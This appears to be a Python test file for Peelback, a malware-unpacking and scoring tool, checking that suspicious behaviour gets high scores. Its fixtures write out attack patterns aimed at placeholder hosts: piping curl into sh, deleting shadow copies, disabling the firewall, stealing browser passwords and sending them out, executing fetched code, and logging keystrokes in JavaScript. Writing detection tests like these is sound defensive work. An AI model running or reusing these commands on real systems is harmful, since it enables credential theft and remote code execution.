"""Scoring fixtures are synthetic observations or programs for Peelback's stand-ins."""

import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
import zipfile

from unpack import LayerWalker
import unpack_javascript
from unpack_score import NEUTRAL_ACTIONS, SCORED_ACTIONS, score_report
from unpack_source import ACTIONS, read

ROOT = Path(__file__).resolve().parent.parent
URL = "https://fixture.invalid/data"
PAYLOAD = r"C:\Fixture\example.exe"
PASSWORDS = r"C:\Fixture\Chrome\User Data\Default\Login Data"
COOKIE = r"C:\Fixture\Chrome\User Data\Default\Network\Cookies"
RUN_KEY = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Fixture"
DEBUG = {"backends": [{"backend": "unicorn", "anti_checks": ["IsDebuggerPresent", "ProcessDebugPort"]}]}


def action(kind, detail, may=False):
    return {"kind": kind, "detail": detail, "may": may}


def behavior(*actions, **report):
    return {"behavior": [action(*args) for args in actions], **report}


def score(*actions, **report):
    return score_report(behavior(*actions, **report))


class ScoreTests(unittest.TestCase):
    def test_new_action_kinds_need_a_scoring_decision(self):
        self.assertEqual(set(ACTIONS), NEUTRAL_ACTIONS | SCORED_ACTIONS)
        self.assertFalse(NEUTRAL_ACTIONS & SCORED_ACTIONS)

    def test_shell_and_windows_script_signals(self):
        cases = (
            (("read", "/home/fixture/.aws/credentials"),),
            (("read", "/etc/shadow"),),
            (("persist", "/home/fixture/.ssh/authorized_keys: test key"),),
            (("persist", "/etc/ld.so.preload: /opt/fixture/test.so"),),
            (("persist", "/etc/cron.d/fixture: /tmp/.fixture/demo"),),
            (("persist", "/home/fixture/.config/systemd/user/test.service: /tmp/.fixture/demo"),),
            (("persist", "/Library/LaunchAgents/test.plist: /tmp/.fixture/demo"),),
            (("protect", "turns SELinux off"),),
            (("protect", "iptables -F (removes the rules of the firewall)"),),
            (("ask-password", "a window made with AppleScript"),),
            (("inject", "/proc/42/mem (writes into the memory of another running program)"),),
            (("unknown-code", "commands from a server"),),
            (("download", URL + " to /tmp/fixture"), ("run", "/tmp/fixture")),
            (("request", "8 more like this: https://fixture.invalid/files/one, https://fixture.invalid/files/two"),
             ("run", "./fixture"), ("run", "5 more like this: ./fixture2, ./fixture3")),
            (("unknown-code", "http://203.0.113.7/fixture (answer from the web)"),),
            (("run", "mshta https://fixture.invalid/example.hta"),),
            (("write", "example.msi"), ("run", "msiexec /i example.msi /qn")),
            (("protection", "changes antivirus exclusions"),),
            (("assembly", "a .NET program from memory"),),
            (("contacts", "address book"), ("send", URL)),
        )
        for rows in cases:
            with self.subTest(rows=rows):
                self.assertGreaterEqual(score(*rows, format="shell")["value"], 40)
        self.assertEqual(score(("assembly", "library.dll"))["value"], 0)
        self.assertLess(score(("run", "uname -a"), ("run", "cc example.c"), ("request", URL))["value"], 15)
        self.assertLess(score(("persist", "/etc/systemd/system/example.service: /opt/fixture/example"),
                              ("append", "/etc/profile.d/example.sh"))["value"], 15)
        self.assertLess(score(("unknown-code", URL + " (answer from the web)"), format="shell")["value"], 15)
        self.assertEqual(score(("checks", "$env:COMPUTERNAME"), ("send", URL, True))["level"], "some")
        self.assertEqual(score(("connect", f"an address that the answer from {URL} names", True))["level"], "some")

    def test_related_download_evidence(self):
        report = behavior(("run", "demo.exe"), ("copy", r"C:\Temp\part1+part2 to C:\Temp\demo.exe"),
                          ("download", URL + r" to C:\Temp\part1"))
        self.assertGreaterEqual(score_report(report)["value"], 40)
        report = behavior(("run", r'"C:\\Temp\\demo.exe"', True))
        result = score_report(report, script_children=[({"name": "inner.ps1"}, behavior(("download", URL + r" to C:\\Temp\\demo.exe")))])
        self.assertEqual(result["value"], 41)
        self.assertEqual(result["reasons"][0]["file"], "inner.ps1")
        report = behavior(("request", "https://fixture.invalid/demo.exe"), ("write", r"C:\Temp\demo.exe"),
                          ("run", r"C:\Temp\demo.exe"))
        self.assertEqual(score_report(report)["value"], 41)

    def test_windows_share_and_script_handoff(self):
        path = r"C:\Temp\fixture.ps1"
        start = "run", f'powershell -File "{path}"'
        report = behavior(start)
        copied = behavior(("copy", rf"\\fixture.invalid\share\fixture.ps1 to {path}"), start)
        self.assertEqual(score_report(copied)["value"], 82)
        curled = behavior(("run", f'cmd /c curl -o "{path}" {URL}'), start)
        self.assertEqual(score_report(curled)["value"], 82)
        child = behavior(("request", URL), ("write", path))
        result = score_report(report, script_children=[({"name": "embedded.js"}, child)])
        self.assertEqual(result["value"], 41)
        self.assertIn("embedded.js", result["reasons"][0]["detail"])

    def test_starting_a_written_script_or_code_received_from_a_server(self):
        path = r"C:\Temp\fixture.ps1"
        result = score(("write", path), ("run", f'powershell -File "{path}"'), format="javascript")
        self.assertGreaterEqual(result["value"], 70)
        layers = [{"id": 0}, {"id": 1, "parent": 0, "origin": r"written to C:\Fixture\demo.cab"},
                  {"id": 2, "parent": 1, "name": "demo.exe"}]
        self.assertGreaterEqual(score(("run", r"C:\Fixture\Demo\demo.exe"), layers=layers)["value"], 60)
        self.assertGreaterEqual(score(("run", 'powershell "$x=\'' + 'A' * 160 + '\'"'))["value"], 40)
        self.assertGreaterEqual(score(("unknown-code", "RPC response text"), ("request", URL))["value"], 70)
        self.assertEqual(score(("send-data", '{"method":"eth_blockNumber"}'), ("send", URL),
                               ("send", "https://other.fixture.invalid/data"), ("run", "node", True))["level"], "some")

    def test_specific_stores_and_sending(self):
        for path in (PASSWORDS, COOKIE, "fixture/discord/Local Storage/leveldb", "fixture/wallets/test", "fixture/.ssh/id_test"):
            with self.subTest(path=path):
                read_only = score(("read", path))
                sending = score(("read", path), ("send", URL))
                self.assertEqual(read_only["value"], 60)
                self.assertGreater(sending["value"], read_only["value"])
                self.assertIn(path, sending["reasons"][0]["detail"])
        self.assertEqual(score(("write", PASSWORDS), ("send", URL))["value"], 0)
        self.assertEqual(score(("read", "fixture/cookies.txt"), ("send", URL))["value"], 0)

    def test_strong_actions(self):
        cases = [
            (("download", URL + " to " + PAYLOAD), ("run", f'"{PAYLOAD}"')),
            (("unknown-code", "answer from the web"), ("request", URL)),
            (("run", "cmd.exe <socket>"), ("connect", "fixture.invalid:4242")),
            (("inject", "WriteProcessMemory"), ("inject", "CreateRemoteThread")),
            (("shellcode", "RtlMoveMemory"), ("shellcode", "CreateThread")),
            (("run", "netsh advfirewall set allprofiles state off"),),
            (("run", "vssadmin delete shadows"),),
            (("run", "wevtutil cl Fixture"),),
            (("write", PAYLOAD), ("registry", f"{RUN_KEY} = {PAYLOAD}")),
            (("write", PAYLOAD), ("persist", f'schtasks /create /tr "{PAYLOAD}"')),
            (("write", PAYLOAD), ("persist", f'sc create Fixture binpath= "{PAYLOAD}" start= auto')),
            (("write", r"C:\Fixture\Start Menu\Programs\Startup\fixture.cmd"),),
            (("keys", "keyboard hook"), ("send", URL)),
            (("form", "input[name=password]"), ("send", URL)),
            (("run", "powershell -EncodedCommand ZgBpAHgAdAB1AHIAZQA="),),
            (("request", "https://discord.com/api/webhooks/123/fixture-token"),),
            (("send", "https://api.telegram.org/bot123:fixture/sendMessage"),),
            (("clipboard", ""), ("clipboard", "0x" + "0" * 40)),
        ]
        for items in cases:
            with self.subTest(items=items):
                result = score(*items)
                self.assertGreaterEqual(result["value"], 40)
                self.assertEqual(sum(row["points"] for row in result["reasons"]), result["value"])
                self.assertTrue(all(row["what"] and row["detail"] for row in result["reasons"]))
                self.assertNotIn("fixture-token", json.dumps(result))
        for label, data in (
            ("page", {"id": 1, "parent": 0, "name": "fixture.exe", "format": "pe", "origin": "file that the page builds itself"}),
            ("service", {"id": 1, "parent": 0, "name": "fixture.exe", "format": "pe",
                         "origin": f"written to {PAYLOAD}", "run": "scheduled"}),
        ):
            with self.subTest(label=label):
                self.assertGreaterEqual(score(layers=[{"id": 0, "parent": None}, data])["value"], 40)

    def test_windows_records(self):
        seen = {"files_written": [{"path": PAYLOAD}], "commands": [f'"{PAYLOAD}"'],
                "registry_written": [{"key": RUN_KEY.rpartition("\\")[0], "name": "Fixture", "value": PAYLOAD}]}
        report = {"format": "pe", "backends": [{"backend": "unicorn", "arch": "x64", "behavior": seen}],
                  "network": {"downloads": [{"url": URL, "file": PAYLOAD}]}}
        self.assertEqual(score_report(report)["level"], "very-high")
        self.assertIn(URL, score_report(report)["reasons"][0]["detail"])
        seen["processes"] = [{"name": "fixture.exe", "memory_written": True, "code_started": True}]
        result = score_report(report)
        self.assertTrue(any("inside another program" in item["what"] for item in result["reasons"]))
        self.assertEqual(sum(item["points"] for item in result["reasons"]), result["value"])

    def test_a_download_to_an_unknown_path(self):
        one_of_two, other = "‹%PUBLIC%\\a.exe or %PUBLIC%\\b.exe›", "‹%PUBLIC%\\a.exe or %PUBLIC%\\c.exe›"
        scripts = "‹%PUBLIC%\\a.ps1 or %PUBLIC%\\b.ps1›"
        for path, step, linked in (
                (one_of_two, one_of_two, True), (one_of_two, f'"{one_of_two}" /q', True), ("‹d›\\a.exe", "cmd /c ‹d›\\a.exe", True),
                ("‹%A% or %B%›\\a.exe", "‹%A% or %B%›\\a.exe", True), ("‹a ‹b› or c›\\a.exe", "‹a ‹b› or c›\\a.exe", True),
                (scripts, "powershell -ep bypass -File " + scripts, True), ("%TEMP%\\‹n›.exe", "%TEMP%\\‹n›.exe", True),
                (one_of_two, other, False), (one_of_two, "%PUBLIC%\\a.exe", False), ("‹d›\\a.exe", "‹e›\\a.exe", False),
                ("‹d›\\a.exe", "‹d›\\b.exe", False), ("‹d›\\a.exe", "‹d›\\x\\a.exe", False), ("‹d›\\a.exe", "C:\\x\\‹d›\\a.exe", False),
                ("%TEMP%\\‹n›.exe", "%TEMP%\\‹m›.exe", False), ("‹d›\\a.exe", "notepad ‹d›\\a.exe", False)):
            with self.subTest(path=path, step=step):
                self.assertEqual(score(("download", f"{URL} to {path}"), ("run", step))["level"], "very-high" if linked else "low")
        for copied, level in ((one_of_two, "very-high"), (other, "low"), ("‹d›\\b.exe", "low")):
            steps = ("download", f"{URL} to {one_of_two}"), ("copy", f"{copied} to C:\\x.exe"), ("run", "C:\\x.exe")
            self.assertEqual(score(*steps)["level"], level)
        for script in ("if ($q) { $x = 'C:\\a.exe' } else { $x = 'C:\\b.exe' }; iwr $u -OutFile $x; saps $x".replace("$u", URL),
                       "$d = Get-Folder; iwr $u -OutFile \"$d\\a.exe\"; saps \"$d\\a.exe\"".replace("$u", URL)):
            self.assertEqual(score_report(read(script.encode(), "powershell", "a.ps1", 20).report("powershell"))["level"], "very-high", script)

    def test_ordinary_combinations(self):
        capabilities = [{"abilities": [{"can": "write into other programs"}, {"can": "watch the keyboard or mouse"}]}]
        cases = [
            behavior(("write", PAYLOAD), ("run", PAYLOAD),
                     ("registry", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Uninstall\Fixture = example.exe")),
            behavior(("download", URL + " to " + PAYLOAD), ("run", r"C:\Other\example.exe")),
            behavior(("download", URL + " to " + PAYLOAD), ("run", f'clang "{PAYLOAD}"')),
            behavior(("request", URL), ("run", "clang fixture.c"), ("write", "fixture.c")),
            behavior(("request", URL), ("run", "powershell -Command Get-Date"), ("write", PAYLOAD)),
            behavior(("keys", "SetWindowsHookExW"), capabilities=capabilities),
            behavior(("inject", "WriteProcessMemory"), capabilities=capabilities),
            behavior(("read", "wallet.txt"), ("request", "https://example.invalid/"), iocs={"ipv4": ["10.0.0.1"]}),
            behavior(("form", "input[type=password]"), ("request", URL)),
            behavior(("form", "input[type=password]"), ("send", "/login")),
            behavior(packer_candidates=[{"family": "UPX"}], capabilities=capabilities),
            behavior(packer_candidates=[{"family": "UPX"}], capabilities=capabilities, about={"signer": "Fixture"}),
            {"backends": [{"anti_checks": ["IsDebuggerPresent"]}]},
            {"backends": [{"anti_checks": ["RegOpenKey(HKLM\\SOFTWARE\\VMware, Inc.\\VmxLog)",
                                           "RegOpenKey(HKLM\\SOFTWARE\\Wow6432Node\\VMware, Inc.)"]}]},
            {"backends": [{"dumped_payloads": [{"kind": "shellcode", "started": True, "origin": "executed memory"}]}],
             "packer_candidates": [{"family": "PECompact"}]},
        ]
        for report in cases:
            with self.subTest(report=report):
                self.assertEqual(score_report(report)["level"], "low")

    def test_weights_monotonic_and_deduplicated(self):
        uncertain = score(("read", PASSWORDS, True))
        certain = score(("read", PASSWORDS))
        self.assertEqual(uncertain["value"] * 2, certain["value"])
        self.assertTrue(uncertain["reasons"][0]["what"].startswith("May read"))
        self.assertEqual(score(("read", PASSWORDS), ("read", PASSWORDS, True), ("read", COOKIE)), certain)
        checks = [*DEBUG["backends"], {"anti_checks": ["QEMU"]}]
        items = (("read", PASSWORDS), ("send", URL), ("run", "powershell -enc ZgBpAHgAdAB1AHIAZQA="))
        values = [score(*items[:n], backends=checks)["value"] for n in range(4)]
        self.assertEqual(values, sorted(values))
        self.assertLess(values[-1], 100)
        self.assertEqual(score_report(DEBUG)["value"], score(("checks", "hypervisor", True), **DEBUG)["value"])
        self.assertEqual(score_report(DEBUG)["value"], 18)
        web = ("unknown-code", "answer from the web")
        self.assertEqual(score(web)["value"], score(web, ("request", URL, True))["value"])
        self.assertEqual(score(web, format="shell")["value"], score(web, ("request", URL), format="shell")["value"])

    def test_missing_damaged_and_limits(self):
        malformed = {"actions": [None, {"what": []}], "behavior": False, "layers": "bad", "network": {"downloads": [None]},
                     "capabilities": [None, {"abilities": {"can": []}}], "packing_signs": 15, "backends": [{}, [], None]}
        for report in ({}, None, malformed):
            self.assertEqual(score_report(report)["value"], 0)
        self.assertEqual(score_report({}, [("broken", {"score": {"value": 50, "level": []}})])["value"], 0)
        cases = (
            ({"format": "pe"}, "emulator"),
            ({"still_packed": True}, "still packed"),
            ({"status": "partial"}, "part of"),
            ({"layers": [{"locked": "password"}]}, "password"),
            ({"backends": [{"backend": "unicorn", "ended": "time"}]}, "time limit"),
            ({"format": "pe", "about": {"managed": True}}, ".NET"),
            ({"format": "python-bytecode"}, "compiled Python"),
        )
        for report, key in cases:
            result = score_report(report)
            self.assertIn(key, result["limit"])
            self.assertEqual(result["text"], "Peelback saw nothing that stands out.")

    def test_a_script_that_was_not_read_is_not_low(self):
        stopped = {"format": "powershell", "warnings": ["a.ps1: Reading this program took too long and was stopped, so this list can be incomplete."]}
        result = score_report(stopped)
        self.assertEqual((result["value"], result["level"]), (0, "unknown"))
        self.assertIn("time limit", result["limit"])
        self.assertEqual(score_report({}, [("a.ps1", {"score": result})])["level"], "unknown")
        # A harmless step or a small sign does not make it low, and a clear sign still counts.
        for behavior, level in (([{"kind": "read", "detail": "C:\\a.txt"}], "unknown"), ([{"kind": "append", "detail": "C:\\log.txt"}], "unknown"),
                                ([{"kind": "read", "detail": PASSWORDS}, {"kind": "send", "detail": URL}], "very-high")):
            result = score_report({**stopped, "behavior": behavior})
            self.assertEqual(result["level"], level)
            self.assertIn("time limit", result["limit"])
        for note in ("The script is larger or runs longer than Peelback follows", "Peelback failed on a part of this script"):
            self.assertEqual(score_report({"about": {"text": [note + ", so this list can be incomplete."]}})["level"], "unknown")
        self.assertEqual(score_report({"warnings": ["A loop in it has no end, so the script keeps running."]})["level"], "low")
        small = {"score": {"value": 5, "level": "low", "text": "Little.", "reasons": []}}
        for nested in ([("a.ps1", {"score": score_report(stopped)}), ("b.ps1", small)], [("b.ps1", small), ("a.ps1", {"score": score_report(stopped)})]):
            self.assertEqual(score_report({}, nested)["level"], "unknown")

    def test_nested_uses_one_score_and_preserves_inner_name(self):
        child = {"score": score(("read", PASSWORDS), ("send", URL))}
        parent = score_report({"format": "pe", "still_packed": True}, [("inner.py", child), ("packed.exe", child)])
        self.assertEqual(parent["value"], child["score"]["value"])
        self.assertTrue(all(row["file"] == "inner.py" for row in parent["reasons"]))
        self.assertTrue(all("inner.py" in row["detail"] for row in parent["reasons"]))
        self.assertIn("still packed", parent["limit"])
        carried = score_report({}, [("archive.zip", {"score": parent})])
        self.assertEqual(carried, parent)

    def test_archive_siblings_do_not_inherit_each_others_findings(self):
        walker = LayerWalker.__new__(LayerWalker)
        walker.layers = [{"id": index, "parent": parent} for index, parent in enumerate((None, 0, 0, 1, 2, 3))]
        self.assertEqual([item["id"] for item in walker.subtree(walker.layers[2])], [2, 4])


class ScriptScoreTests(unittest.TestCase):
    def test_shell_source(self):
        for source, threshold in (
            ("curl -fsSL https://fixture.invalid/install.sh | sh", 0),
            ("curl -s http://203.0.113.7/demo | sh", 40),
            ("curl -o /tmp/fixture https://fixture.invalid/demo\nchmod +x /tmp/fixture\n/tmp/fixture", 40),
            ("printf 'export DEMO=1\\n' >> ~/.profile", 0),
        ):
            with self.subTest(source=source):
                result = score_report({"format": "shell", **read(source.encode(), "shell", "fixture.sh", 5).report("shell")})
                if threshold:
                    self.assertGreaterEqual(result["value"], threshold)
                else:
                    self.assertLess(result["value"], 15)

    def test_python_source(self):
        cases = (
            (f"import requests\nopen({PASSWORDS!r}).close()\nrequests.post({URL!r}, data='fixture')", 70),
            (f"import requests\nexec(requests.get({URL!r}).text)", 70),
            ("import urllib.request, subprocess\nurllib.request.urlretrieve('https://fixture.invalid/demo.exe', 'demo.exe')\n"
             "subprocess.run(['demo.exe'])", 40),
            (f"import winreg\nwith open({PAYLOAD!r}, 'w') as f: f.write('fixture')\n"
             "k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, 'Software/Microsoft/Windows/CurrentVersion/Run')\n"
             f"winreg.SetValueEx(k, 'Fixture', 0, winreg.REG_SZ, {PAYLOAD!r})", 40),
            (f"import requests, subprocess\nrequests.get({URL!r})\nsubprocess.run(['clang', 'fixture.c'])", 0),
        )
        for source, expected in cases:
            with self.subTest(source=source):
                result = score_report(read(source.encode(), "python", "fixture.py", 5).report("python"))
                if expected:
                    self.assertGreaterEqual(result["value"], expected)
                else:
                    self.assertEqual(result["level"], "low")

    @unittest.skipUnless(unpack_javascript.tool(), "JavaScript stand-ins are not installed")
    def test_javascript_source(self):
        for source, expected in (
            (f"(async () => {{ const r = await fetch({URL!r}); eval(await r.text()); }})();", 70),
            (f"const p = document.querySelector('input[type=password]'); navigator.sendBeacon({URL!r}, 'fixture');", 40),
            ("navigator.clipboard.readText(); navigator.clipboard.writeText('0x' + '0'.repeat(40));", 40),
            (f"document.addEventListener('keydown', e => fetch({URL!r} + '?k=' + e.key));", 25),
            (f"document.addEventListener('keydown', () => 'fixture'); fetch({URL!r});", 0),
        ):
            with self.subTest(source=source):
                result = score_report(read(source.encode(), "javascript", "fixture.js", 5).report("javascript"))
                if expected:
                    self.assertGreaterEqual(result["value"], expected)
                else:
                    self.assertEqual(result["level"], "low")

    def test_java_class(self):
        report = behavior(("read", "/home/fixture/.ssh/id_test"), ("send", URL), format="java-class")
        self.assertGreaterEqual(score_report(report)["value"], 60)

    def test_cli_scores_before_integrity(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            incoming = root / "fixture.zip"
            output = root / "out"
            with zipfile.ZipFile(incoming, "w") as archive:
                archive.writestr("inner.py", f"open({PASSWORDS!r}).close()")
                archive.writestr("ordinary.py", "print('fixture')")
            command = [sys.executable, "-B", str(ROOT / "unpack.py")]
            env = {**os.environ, "PEELBACK_UNSAFE_HOST_CLI": "1"}
            subprocess.run([*command, str(incoming), "--recursive", "--unpack-only", "-o", str(output)],
                           env=env, check=True, capture_output=True, timeout=15)
            report = json.loads((output / "report.json").read_text(encoding="utf-8"))
            inner = next(item for item in report["layers"] if item["name"] == "inner.py")
            self.assertIn("pe_report_sha256", inner)
            nested = json.loads((output / inner["pe_report"]).read_text(encoding="utf-8"))
            self.assertEqual(report["score"]["value"], nested["score"]["value"])
            self.assertIn("How suspicious this looks: 60 of 100, suspicious", (output / "summary.md").read_text(encoding="utf-8"))
            subprocess.run([*command, "--verify", str(output)], env=env, check=True, capture_output=True, timeout=15)


if __name__ == "__main__":
    unittest.main()
